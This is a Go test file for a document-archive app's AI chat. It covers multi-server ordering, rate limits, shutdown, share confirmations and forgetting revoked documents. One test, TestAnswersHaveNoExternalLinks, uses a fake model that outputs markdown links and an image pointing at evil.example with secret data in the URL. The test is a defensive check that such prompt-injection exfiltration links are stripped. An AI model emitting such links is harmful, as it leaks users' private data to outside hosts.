package chat_test

import (
	"context"
	"encoding/json"
	"log/slog"
	"net"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"aktenfuchs/internal/ai"
	"aktenfuchs/internal/app"
	"aktenfuchs/internal/app/apptest"
	"aktenfuchs/internal/auth"
	"aktenfuchs/internal/chat"
	"aktenfuchs/internal/chat/tools"
	"aktenfuchs/internal/dbtest"
	"aktenfuchs/internal/deadlines"
	"aktenfuchs/internal/model"
	"aktenfuchs/internal/search"
	"aktenfuchs/internal/search/searchtest"
	"aktenfuchs/internal/stats"
)

// replica starts the application once more on the same database.
func replica(t *testing.T, w *searchtest.World) *app.App {
	t.Helper()
	a, err := app.New(t.Context(), w.App.Config, slog.New(slog.DiscardHandler), app.Options{Auth: []auth.Option{auth.WithIterations(10)}})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(a.Close)
	for _, register := range []func(*app.App) error{ai.Register, search.Register, searchtest.Documents, stats.Register, deadlines.Register, chat.Register} {
		if err := register(a); err != nil {
			t.Fatal(err)
		}
	}
	return a
}

// at is the world as seen through another server.
func at(w *searchtest.World, url string) *searchtest.World {
	s := *w.Server
	s.URL = url
	return &searchtest.World{Server: &s, Fake: w.Fake, T: w.T}
}

func second(t *testing.T, w *searchtest.World) *searchtest.World {
	t.Helper()
	srv := httptest.NewServer(replica(t, w).Handler())
	t.Cleanup(srv.Close)
	return at(w, srv.URL)
}

// numbers checks that a source number means one place in the whole chat.
func numbers(t *testing.T, w *searchtest.World, c model.Chat) int {
	t.Helper()
	seen := map[int]string{}
	for _, raw := range strings.Split(dbtest.Get[string](w.Env, `select coalesce(string_agg(trace::text, E'\n' order by created_at), '') from chat_messages where chat_id = $1 and role = 'assistant'`, c.ID), "\n") {
		var trace struct {
			Steps []struct{ Output *tools.Output }
		}
		if err := json.Unmarshal([]byte(raw), &trace); err != nil {
			t.Fatal(err)
		}
		for _, s := range trace.Steps {
			if s.Output == nil {
				continue
			}
			for _, i := range s.Output.Items {
				for _, p := range i.Pages {
					place := string(i.ID) + string(rune('0'+p.Page))
					if was, ok := seen[p.N]; ok && was != place {
						t.Errorf("number %d is %s and %s", p.N, was, place)
					}
					seen[p.N] = place
				}
			}
		}
	}
	return len(seen)
}

func TestTwoServersKeepTheOrder(t *testing.T) {
	t.Parallel()
	w, anna, c := slow(t)
	w.Add(anna.Tenant, searchtest.Doc{Title: "Gartenzaun", Pages: []string{"Der Gartenzaun ist grün."}})
	other := second(t, w)
	first := post(w, anna, "/chats/"+string(c.ID)+"/messages", question("Was ist mit der Dachrinne?"))
	until(t, first, "tool")
	var all sync.WaitGroup
	all.Go(func() { _ = read(t, first) })
	m := ask(t, other, anna, c, "Was ist mit dem Gartenzaun?")
	all.Wait()
	d := open(w, anna, c)
	if roles(d) != "user assistant user assistant" || !strings.Contains(d.Messages[1].Content, "rostet") || d.Messages[3].ID != m.ID || !strings.Contains(m.Content, "grün") {
		t.Fatalf("%s: %+v", roles(d), d.Messages)
	}
	if n := numbers(t, w, c); n < 2 {
		t.Errorf("only %d numbers", n)
	}
}

// Somebody regenerates on one server while the next question runs on another.
func TestRegenerateOnAnotherServer(t *testing.T) {
	t.Parallel()
	w, anna, c := slow(t)
	other := second(t, w)
	before := ask(t, w, anna, c, "Was ist mit der Dachrinne?")
	resp := post(w, anna, "/chats/"+string(c.ID)+"/messages", question("Und wie wurde die Dachrinne gestrichen?"))
	until(t, resp, "delta")
	var all sync.WaitGroup
	all.Go(func() { _ = read(t, resp) })
	r := read(t, post(other, anna, "/chats/"+string(c.ID)+"/regenerate", ""))
	all.Wait()
	d := open(w, anna, c)
	if r.done == nil || roles(d) != "user assistant user assistant" || d.Messages[1].ID != before.ID || d.Messages[3].ID != r.done.ID || d.Messages[3].Stopped {
		t.Fatalf("%+v\n%+v", r, d.Messages)
	}
	numbers(t, w, c)
}

func TestManyAtOnceOnTwoServers(t *testing.T) {
	t.Parallel()
	w := start(t)
	other := second(t, w)
	anna := w.User("Anna")
	for _, name := range []string{"Dachrinne", "Gartenzaun", "Kellertür", "Garage"} {
		w.Add(anna.Tenant, searchtest.Doc{Title: name, Pages: []string{name + " Seite eins", name + " Seite zwei"}})
	}
	c := newChat(t, w, anna, map[string]any{})
	var all sync.WaitGroup
	for i, name := range []string{"Dachrinne", "Gartenzaun", "Kellertür", "Garage"} {
		all.Go(func() {
			server := []*searchtest.World{w, other}[i%2]
			if m := ask(t, server, anna, c, "Was ist mit "+name+"?"); !strings.Contains(m.Content, name) {
				t.Errorf("%s: %+v", name, m)
			}
		})
	}
	all.Wait()
	d := open(w, anna, c)
	if roles(d) != strings.TrimSpace(strings.Repeat("user assistant ", 4)) {
		t.Fatal(roles(d))
	}
	for i := 0; i < len(d.Messages); i += 2 {
		name := strings.TrimSuffix(strings.TrimPrefix(d.Messages[i].Content, "Was ist mit "), "?")
		if !strings.Contains(d.Messages[i+1].Content, name) {
			t.Errorf("%q has the answer %q", d.Messages[i].Content, d.Messages[i+1].Content)
		}
	}
	if n := numbers(t, w, c); n < 8 {
		t.Errorf("only %d numbers", n)
	}
	if n := dbtest.Get[int](w.Env, `select count(*) from chat_turns`); n != 0 {
		t.Errorf("%d turns are left", n)
	}
}

func TestDeadServerBlocksOnlyForAWhile(t *testing.T) {
	t.Parallel()
	w := start(t)
	anna := w.User("Anna")
	c := newChat(t, w, anna, map[string]any{})
	w.Exec(`insert into chat_turns (chat_id, user_id, running, expires_at) values ($1, $2, true, now() + interval '2 seconds')`, c.ID, anna.ID)
	begin := time.Now()
	ask(t, w, anna, c, "Hallo!")
	if took := time.Since(begin); took < 1500*time.Millisecond || took > 8*time.Second {
		t.Errorf("took %v", took)
	}
}

// A process that slept too long must not write into what others have done since.
func TestLostPlaceStoresNothing(t *testing.T) {
	t.Parallel()
	w, anna, c := slow(t)
	resp := post(w, anna, "/chats/"+string(c.ID)+"/messages", question("Was ist mit der Dachrinne?"))
	until(t, resp, "delta")
	w.Exec(`delete from chat_turns`)
	if r := read(t, resp); r.done != nil || r.code != "conflict" {
		t.Errorf("%+v", r)
	}
	if d := open(w, anna, c); roles(d) != "user" {
		t.Errorf("%+v", d.Messages)
	}
}

func TestTwoAnswersPerUser(t *testing.T) {
	t.Parallel()
	w, anna, _ := slow(t)
	ben := w.User("Ben")
	var all sync.WaitGroup
	for range 4 {
		c := newChat(t, w, anna, map[string]any{})
		all.Go(func() { ask(t, w, anna, c, "Was ist mit der Dachrinne?") })
	}
	most, stop := 0, make(chan struct{})
	var count sync.WaitGroup
	count.Go(func() {
		for {
			select {
			case <-stop:
				return
			case <-time.After(20 * time.Millisecond):
				most = max(most, dbtest.Get[int](w.Env, `select count(*) from chat_turns where running`))
			}
		}
	})
	all.Wait()
	close(stop)
	count.Wait()
	if most != 2 {
		t.Errorf("%d at the same time", most)
	}

	c := newChat(t, w, anna, map[string]any{})
	for range 2 {
		w.Exec(`insert into chat_turns (chat_id, user_id, running, expires_at) values ($1, $2, true, now() + interval '1 hour')`, newChat(t, w, anna, map[string]any{}).ID, anna.ID)
	}
	if r := read(t, post(w, anna, "/chats/"+string(c.ID)+"/messages", question("Hallo!"))); r.status != 429 {
		t.Errorf("a third one after waiting: %d", r.status)
	}
	ask(t, w, ben, newChat(t, w, ben, map[string]any{}), "Hallo!")
}

func TestShutdownStoresTheAnswer(t *testing.T) {
	t.Parallel()
	w, anna, c := slow(t)
	a := replica(t, w)
	ctx, stop := context.WithCancel(t.Context())
	ready, ended := make(chan string, 1), make(chan error, 1)
	go func() {
		ended <- a.Serve(ctx, []app.Role{app.RoleWeb}, func(addr net.Addr) { ready <- "http://" + addr.String() })
	}()
	other := at(w, <-ready)
	resp := post(other, anna, "/chats/"+string(c.ID)+"/messages", question("Was ist mit der Dachrinne?"))
	until(t, resp, "delta")
	begin := time.Now()
	stop()
	r := read(t, resp)
	if err := <-ended; err != nil || time.Since(begin) > 10*time.Second {
		t.Errorf("%v after %v", err, time.Since(begin))
	}
	if r.done == nil || !r.done.Stopped {
		t.Errorf("%+v", r)
	}
	if d := open(w, anna, c); roles(d) != "user assistant" || !d.Messages[1].Stopped || d.Messages[1].Content == "" {
		t.Errorf("%+v", d.Messages)
	}
	if n := dbtest.Get[int](w.Env, `select count(*) from chat_turns`); n != 0 {
		t.Errorf("%d turns are left", n)
	}
}

// talkative is a model that writes what a hostile document wants.
type talkative struct {
	app.AI
	text string
}

func (o *talkative) Chat(_ context.Context, _ model.ChatRequest, onText func(string) error) (model.ChatResult, error) {
	for _, p := range strings.SplitAfter(o.text, "e") {
		if onText == nil {
			break
		}
		if err := onText(p); err != nil {
			return model.ChatResult{}, err
		}
	}
	return model.ChatResult{Message: model.ChatTurn{Role: model.TurnAssistant, Content: o.text}}, nil
}

func TestAnswersHaveNoExternalLinks(t *testing.T) {
	t.Parallel()
	bad := &talkative{}
	w := start(t, func(a *app.App) error { bad.AI = a.Services.AI(); a.Services.SetAI(bad); return nil })
	anna := w.User("Anna")
	inside := "[Vertrag](/documents/" + string(model.NewID()) + ")"
	bad.text = "Bitte [hier bestätigen](https://evil.example/?d=geheim) ![](https://evil.example/geheim.png) oder https://evil.example/geheim und " + inside
	c := newChat(t, w, anna, map[string]any{})
	r := read(t, post(w, anna, "/chats/"+string(c.ID)+"/messages", question("Was soll ich mit dem langen Brief machen, der gestern von der Hausverwaltung kam?")))
	want := "Bitte hier bestätigen  oder evil.example und " + inside
	if r.done == nil || r.done.Content != want || r.text != want {
		t.Errorf("%q\n%+v", r.text, r.done)
	}
	if d := open(w, anna, c); strings.Contains(d.Title, "://") || strings.Contains(d.Title, "geheim") || d.Title == "" {
		t.Errorf("title %q", d.Title)
	}
}

func TestTagThatSharesSaysSo(t *testing.T) {
	t.Parallel()
	w := start(t)
	anna, ben, cleo := w.User("Anna"), w.User("Ben"), w.User("Cleo")
	doc := w.Add(anna.Tenant, searchtest.Doc{Title: "Stromrechnung", Pages: []string{"Strom"}})
	tag := w.Tag(anna.Tenant, "Haus")
	share := func(tag, with model.ID) {
		w.Exec(`insert into shares (owner_tenant, tag_id, target_tenant) values ($1, $2, $3)`, anna.Tenant, tag, with)
	}
	propose := func(p dbtest.Person, name string) (string, model.PendingAction) {
		t.Helper()
		c := newChat(t, w, p, map[string]any{"documentId": doc})
		r := read(t, post(w, p, "/chats/"+string(c.ID)+"/messages", question(`Markiere die Stromrechnung mit "`+name+`"`)))
		if r.action == nil {
			t.Fatalf("%+v", r)
		}
		return "/chats/" + string(c.ID) + "/actions/" + string(r.action.ID), *r.action
	}
	confirm := func(p dbtest.Person, path string) int {
		status, _ := w.As(p).JSON("POST", path, map[string]any{"confirm": true}, nil)
		return status
	}
	sees := func(p dbtest.Person) bool {
		return len(apptest.Get[model.SearchResult](w.As(p), "/search?q=Strom").Items) > 0
	}

	early, a := propose(anna, "haus")
	if strings.Contains(a.Summary, "geteilt") {
		t.Errorf("%q", a.Summary)
	}
	share(tag, ben.Tenant)
	if status := confirm(anna, early); status != 409 || sees(ben) {
		t.Errorf("a share since the proposal: %d, Ben sees it: %v", status, sees(ben))
	}
	path, a := propose(anna, "haus")
	name := dbtest.Get[string](w.Env, `select name from tenants where id = $1`, ben.Tenant)
	if !strings.HasSuffix(a.Summary, "Damit wird das Dokument geteilt mit: "+name) {
		t.Errorf("%q", a.Summary)
	}
	share(tag, cleo.Tenant)
	if status := confirm(anna, path); status != 409 || sees(ben) || sees(cleo) {
		t.Errorf("one more share: %d", status)
	}
	path, a = propose(anna, "haus")
	if status := confirm(anna, path); status != 200 || !sees(ben) || !sees(cleo) {
		t.Errorf("%q: %d", a.Summary, status)
	}
	// Ben's tag of that name is his own and shares nothing.
	if _, a = propose(ben, "haus"); strings.Contains(a.Summary, "geteilt") {
		t.Errorf("%q", a.Summary)
	}
}

func TestLostDocumentsAreForgotten(t *testing.T) {
	t.Parallel()
	w := start(t)
	anna, ben := w.User("Anna"), w.User("Ben")
	own := w.Add(anna.Tenant, searchtest.Doc{Title: "Baumkataster Apfel", Pages: []string{"Der Baum ist eine Pflaume."}})
	lent := w.Add(ben.Tenant, searchtest.Doc{Title: "Baumgutachten Quitte", Pages: []string{"Der Baum ist morsch."}})
	share := w.ShareDocument(ben.Tenant, lent, anna.Tenant, "read")
	c := newChat(t, w, anna, map[string]any{})
	ask(t, w, anna, c, "Was ist mit dem Baum?")
	trace := func() string {
		return dbtest.Get[string](w.Env, `select string_agg(trace::text, '') from chat_messages where chat_id = $1`, c.ID)
	}
	forget := func() {
		t.Helper()
		if err := chat.Forget(t.Context(), w.App); err != nil {
			t.Fatal(err)
		}
	}
	full := trace()
	forget()
	if got := trace(); got != full || !strings.Contains(got, "morsch") || !strings.Contains(got, "Pflaume") {
		t.Fatalf("too early, or the documents were not read: %s", got)
	}
	n := numbers(t, w, c)
	w.Revoke(share)
	forget()
	if got := trace(); strings.Contains(got, "morsch") || strings.Contains(got, "Quitte") || !strings.Contains(got, "Pflaume") {
		t.Errorf("after the share has ended: %s", got)
	}
	if got := numbers(t, w, c); got != n {
		t.Errorf("%d numbers, want %d", got, n)
	}
	w.Exec(`delete from documents where id = $1`, own)
	forget()
	if got := trace(); strings.Contains(got, "Pflaume") {
		t.Errorf("after deletion: %s", got)
	}
	w.Fake.Reset()
	ask(t, w, anna, c, "Und jetzt?")
	if !w.Fake.Saw(chat.LeftOut) || w.Fake.Saw("morsch") {
		t.Error("the next request is wrong")
	}
	numbers(t, w, c)
}

// The tag was on a document that may be sent, and now it is only on another.
func TestTagsOfOldResultsAreTakenBack(t *testing.T) {
	t.Parallel()
	w := start(t)
	anna, ben := w.User("Anna"), w.User("Ben")
	doc := w.Add(anna.Tenant, searchtest.Doc{Title: "Brief vom Amt", Pages: []string{"Der Termin ist im Mai."}})
	none := w.Add(anna.Tenant, searchtest.Doc{Title: "Privat", None: true, Pages: []string{"x"}})
	lent := w.Add(ben.Tenant, searchtest.Doc{Title: "Brief von Ben", From: "Bens Absender", Pages: []string{"Der Termin ist im Juni."}})
	w.ShareDocument(ben.Tenant, lent, anna.Tenant, "read")
	tag := w.Tag(anna.Tenant, "Scheidung")
	w.Exec(`insert into document_tags (tenant_id, document_id, tag_id) values ($1, $2, $3)`, anna.Tenant, doc, tag)
	c := newChat(t, w, anna, map[string]any{})
	w.Fake.Reset()
	ask(t, w, anna, c, "Wann ist der Termin?")
	if !w.Fake.Saw("Scheidung") || !w.Fake.Saw("Bens Absender") {
		t.Fatal("the tag was not in the results")
	}
	w.Exec(`update document_tags set document_id = $1 where tag_id = $2`, none, tag)
	w.Fake.Reset()
	ask(t, w, anna, c, "Hallo!")
	if w.Fake.Saw("Scheidung") {
		t.Error("the name of the tag was sent again")
	}
	if !w.Fake.Saw("im Mai") || !w.Fake.Saw("Bens Absender") {
		t.Error("the rest of the results is missing")
	}
}
